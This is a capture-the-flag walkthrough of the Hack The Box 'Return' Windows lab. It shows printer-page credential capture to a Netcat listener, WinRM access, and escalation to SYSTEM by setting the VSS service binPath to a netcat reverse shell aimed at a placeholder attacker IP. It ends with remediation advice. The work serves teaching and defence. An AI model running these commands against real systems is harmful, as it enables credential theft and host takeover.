# Return — Hack The Box Walkthrough

A walkthrough of the **Return** machine on Hack The Box, covering Windows service discovery, web application enumeration, printer configuration exposure, credential capture through a modified printer destination, WinRM access, and privilege escalation through the Windows **Server Operators** group.

The initial Nmap scan identifies a Windows Server host exposing Active Directory-related services and a web application on port 80. Directory enumeration with Gobuster identifies the web interface. Its printer settings page allows the server address, port, username and password to be configured. By changing the destination to an attacker-controlled listener, the application sends the configured service credentials to that listener. The captured credentials provide access as `svc-printer` through WinRM.

The `svc-printer` account is a member of the **Print Operators** and **Server Operators** groups. Enumeration with WinPEAS identifies that Server Operators has write permissions over multiple service registry keys, including the Volume Shadow Copy service (`VSS`). The walkthrough changes the VSS service binary path to launch a command shell callback, starts the service and receives a connection running as `NT AUTHORITY\SYSTEM`.

> **Disclaimer:** This walkthrough is for the intentionally vulnerable Hack The Box lab only. Perform testing only against systems you own or have explicit permission to assess. Target IP addresses, usernames, passwords and flags are lab-specific. Credentials are represented by placeholders.

## Machine Information

| Property | Details |
|---|---|
| Platform | Hack The Box |
| Machine | Return |
| Operating System | Windows Server 2019 |
| Primary Services | HTTP, SMB, LDAP, Kerberos, WinRM |
| Web Application | Printer settings interface |
| Initial Access | Capture of printer service credentials |
| Initial User | `svc-printer` |
| Privilege Escalation | Server Operators service configuration permissions |
| Target Service | Volume Shadow Copy (`VSS`) |
| Tools | Nmap, Gobuster, Netcat, Evil-WinRM, WinPEAS, Windows Service Control (`sc.exe`) |
| Final Access | `NT AUTHORITY\SYSTEM` |

## Scope

The assessment covers network and service discovery, web directory enumeration, inspection of the printer settings interface, redirection of printer configuration traffic to a controlled listener, credential capture, WinRM access, Windows account and group enumeration, local privilege enumeration, service registry permission analysis, modification of the VSS service binary path, service execution and SYSTEM-level access.

## Objectives

- Identify the exposed Windows services and web application.
- Enumerate the web application on port 80.
- Inspect the printer configuration page.
- Redirect the printer configuration to an authorised test listener.
- Capture the `svc-printer` credentials.
- Establish WinRM access as `svc-printer`.
- Enumerate the account's privileges and group memberships.
- Identify service registry permissions granted to Server Operators.
- Determine whether the VSS service can be modified.
- Use the service configuration weakness to obtain SYSTEM access.
- Retrieve the user and root flags.

## Skills & Tools

`Nmap` · `Gobuster` · `Netcat` · `Printer Configuration` · `Credential Capture` · `Evil-WinRM` · `PowerShell` · `WinPEAS` · `Windows Service Control` · `Server Operators` · `Service Registry Permissions` · `VSS`

## Attack Path

```text
Nmap reconnaissance
        |
        v
Web enumeration on port 80
        |
        v
Discover printer settings interface
        |
        v
Change printer server address to controlled listener
        |
        v
Capture svc-printer credentials
        |
        v
WinRM access as svc-printer
        |
        v
Enumerate account and group memberships
        |
        v
Identify Server Operators membership
        |
        v
Run WinPEAS and inspect service registry permissions
        |
        v
Find writable VSS service configuration
        |
        v
Modify VSS service binary path
        |
        v
Start VSS and receive callback
        |
        v
NT AUTHORITY\SYSTEM
        |
        v
Retrieve root.txt
```

## Walkthrough

### 1. Network Reconnaissance

Start with a full TCP port scan and service/version detection:

```bash
nmap -p- -T4 -A <TARGET_IP>
```

The scan identifies a Windows Server host exposing several Windows and Active Directory services, along with a web service. The screenshot contains the initial port and service inventory.

![Return evidence 01 — Nmap service and version scan](assets/return-stage-01.png)

### 2. Web Directory Enumeration

Enumerate the web server for hidden paths and application endpoints:

```bash
gobuster dir \
  -u http://<TARGET_IP>/ \
  -w /usr/share/wordlists/dirb/common.txt
```

The source screenshot shows the Gobuster scan and the discovered web paths. Browse the web interface and inspect the available settings.

![Return evidence 02 — Gobuster web enumeration](assets/return-stage-02.png)

## Printer Credential Capture

### 3. Inspect the Printer Settings Page

Open the web application on port 80 and navigate to the printer settings page. The interface exposes fields for:

- Server Address
- Server Port
- Username
- Password

The screenshot shows the original configuration. The application uses these values when communicating with its configured printer service.

![Return evidence 03 — Original printer settings](assets/return-stage-03.png)

### 4. Configure the Printer to Reach a Controlled Listener

Change the server address and port to an IP address and port controlled by the tester. The walkthrough uses a listener on port `389`. The username and password fields are configured with the printer service account values used by the application.

Only redirect the configuration to infrastructure you control in the authorised lab.

![Return evidence 04 — Modified printer settings](assets/return-stage-04.png)

### 5. Start a Netcat Listener

On the attacking machine, start a listener on the configured port:

```bash
nc -nvlp 389
```

After the printer settings are saved, the application connects to the listener and sends the configured authentication details. The screenshot shows the incoming connection and the captured `svc-printer` credential. The password is intentionally replaced with a placeholder in this README.

![Return evidence 05 — Netcat listener receiving printer credentials](assets/return-stage-05.png)

## Initial Windows Access

### 6. Establish a WinRM Session as svc-printer

Use the recovered lab credential to authenticate through Evil-WinRM:

```bash
evil-winrm -i <TARGET_IP> \
  -u 'svc-printer' \
  -p '<SVC_PRINTER_PASSWORD>'
```

Verify the current identity:

```powershell
whoami
```

The screenshot confirms an interactive PowerShell session as `svc-printer`.

![Return evidence 06 — Evil-WinRM session as svc-printer](assets/return-stage-06.png)

### 7. Retrieve the User Flag

Navigate to the service account's Desktop:

```powershell
cd C:\Users\svc-printer\Desktop
dir
type user.txt
```

The screenshot confirms the presence and retrieval of `user.txt`. The flag value is not repeated in this README.

![Return evidence 07 — User flag retrieval](assets/return-stage-07.png)

## Windows Privilege Enumeration

### 8. Enumerate the Account's Token Privileges

Inspect the current account's enabled privileges:

```powershell
whoami /priv
```

The screenshot shows the privileges available to `svc-printer`, including several Windows service and system-related privileges. Continue by checking group membership and local privilege escalation paths.

![Return evidence 08 — svc-printer token privileges](assets/return-stage-08.png)

### 9. Enumerate Group Memberships

Review the account:

```powershell
net user svc-printer
```

The output shows that `svc-printer` belongs to the **Print Operators**, **Server Operators** and **Domain Users** groups. Server Operators is particularly important because members can manage services on the domain controller and may have permissions to modify service configuration.

![Return evidence 09 — svc-printer account and group memberships](assets/return-stage-09.png)

### 10. Upload WinPEAS and Supporting Tools

Upload the local privilege enumeration tool and the required networking utility to the target. The source walkthrough places the files in `C:\ProgramData`.

Example Evil-WinRM upload syntax:

```powershell
upload winpeas.exe
upload nc64.exe
```

Use trusted copies of the tools and verify their hashes before transferring them.

![Return evidence 10 — Uploading WinPEAS and nc64.exe](assets/return-stage-10.png)

### 11. Run WinPEAS

Execute WinPEAS to enumerate potential privilege escalation paths:

```powershell
.\winpeas.exe
```

The screenshot shows WinPEAS starting and producing its enumeration output. The next screenshots highlight service registry permissions that are writable by Server Operators.

![Return evidence 11 — WinPEAS execution](assets/return-stage-11.png)

### 12. Identify Writable Service Registry Keys

WinPEAS reports that the **Server Operators** group has `WriteKey` / `GenericWrite` permissions over a number of service registry keys. This is significant because service configuration controls the executable or command launched by the service.

The source output lists multiple affected services. Review the exact service permissions in the target environment rather than assuming that every listed service can be exploited in the same way.

![Return evidence 12 — WinPEAS service registry permission findings](assets/return-stage-12.png)

### 13. Identify the VSS Service

The follow-up output highlights the Volume Shadow Copy service registry key:

```text
HKLM\SYSTEM\CurrentControlSet\Services\VSS
```

The screenshot shows the `VSS` service among the entries for which Server Operators has write permissions. This provides the route used in the walkthrough to modify the service's binary path.

![Return evidence 13 — Writable VSS service registry key](assets/return-stage-13.png)

## Privilege Escalation to SYSTEM

### 14. Modify the VSS Service Binary Path

The walkthrough uses Windows Service Control (`sc.exe`) to change the VSS service's binary path so that service execution launches the callback utility. Replace the callback IP and port with the listener address used in your own authorised lab.

```powershell
sc.exe config VSS binPath= "C:\ProgramData\nc64.exe -e cmd.exe <ATTACKER_IP> <LISTENER_PORT>"
```

The screenshot confirms that the service configuration change succeeds. The subsequent stop attempt reports that the service was not running; the start attempt shown in the screenshot reports a timeout. The callback is nevertheless received in the next stage.

![Return evidence 14 — Modifying the VSS service binary path](assets/return-stage-14.png)

### 15. Receive the SYSTEM Callback

Start a listener on the attacking machine using the same port configured in the service binary path:

```bash
nc -nvlp <LISTENER_PORT>
```

The source screenshot shows the incoming Windows command shell. Verify the security context:

```cmd
whoami
```

The result is:

```text
nt authority\system
```

This confirms successful SYSTEM-level command execution.

![Return evidence 15 — Netcat callback running as NT AUTHORITY SYSTEM](assets/return-stage-15.png)

### 16. Retrieve the Root Flag

Navigate to the Administrator Desktop and read the root flag:

```cmd
cd C:\Users\Administrator\Desktop
dir
type root.txt
```

The final screenshot documents the root flag retrieval. The flag value is omitted from this README.

![Return evidence 16 — Root flag retrieval](assets/return-stage-16.png)

## Key Technical Findings

| Finding | Severity | Impact |
|---|---|---|
| Printer settings interface exposes credential fields | High | Misconfiguration can disclose service credentials |
| Printer service sends credentials to a user-configurable destination | Critical | An attacker-controlled endpoint can capture authentication material |
| `svc-printer` belongs to Server Operators | High | Provides service-management capabilities on the Windows host |
| Server Operators can write to service registry keys | Critical | Allows modification of service configuration |
| VSS service binary path is writable | Critical | Can be changed to execute an attacker-controlled command |
| VSS service execution results in SYSTEM context | Critical | Provides full local compromise |

## Remediation Recommendations

- Restrict access to printer management interfaces to authorised administrators.
- Do not allow untrusted users to change printer server destinations or service credentials.
- Use encrypted and authenticated communication for printer-management traffic.
- Avoid sending reusable credentials to configurable or untrusted endpoints.
- Rotate the `svc-printer` password and any credentials exposed through the printer settings workflow.
- Apply least privilege to service accounts and remove unnecessary membership in Print Operators and Server Operators.
- Avoid granting Server Operators broad write access to service registry keys.
- Review service ACLs and registry permissions for all services, especially those running as SYSTEM.
- Restrict who can change service `ImagePath` / binary path values.
- Use dedicated service identities with only the permissions required by the service.
- Monitor changes to service configuration and registry keys under `HKLM\SYSTEM\CurrentControlSet\Services`.
- Alert on unexpected modifications to the VSS service configuration.
- Monitor service creation, service start events and unusual child processes launched by services.
- Restrict outbound connections from domain controllers and other sensitive Windows hosts.
- Keep endpoint detection and response monitoring enabled on servers.
- Review privileged local and domain group memberships regularly.

## References

- [Hack The Box](https://www.hackthebox.com/)
- [Nmap Reference Guide](https://nmap.org/book/man.html)
- [Gobuster](https://github.com/OJ/gobuster)
- [Netcat](https://nc110.sourceforge.io/)
- [Evil-WinRM](https://github.com/Hackplayers/evil-winrm)
- [WinPEAS](https://github.com/peass-ng/PEASS-ng/tree/master/winPEAS)
- [Microsoft — sc.exe config](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/sc-config)
- [Microsoft — Volume Shadow Copy Service](https://learn.microsoft.com/en-us/windows-server/storage/file-server/volume-shadow-copy-service)

---

*All 16 screenshots are embedded directly in this README using standard Markdown image syntax. Images are stored in `assets/` and preserve their original DOCX order: Nmap scan; Gobuster enumeration; original printer settings; modified printer settings; Netcat credential capture; WinRM session as svc-printer; user flag; token privileges; account group memberships; tool uploads; WinPEAS execution; writable service registry findings; VSS service permission; VSS binary-path modification; SYSTEM callback; and root-flag retrieval. Passwords and the user/root flag values are not reproduced in this README.*
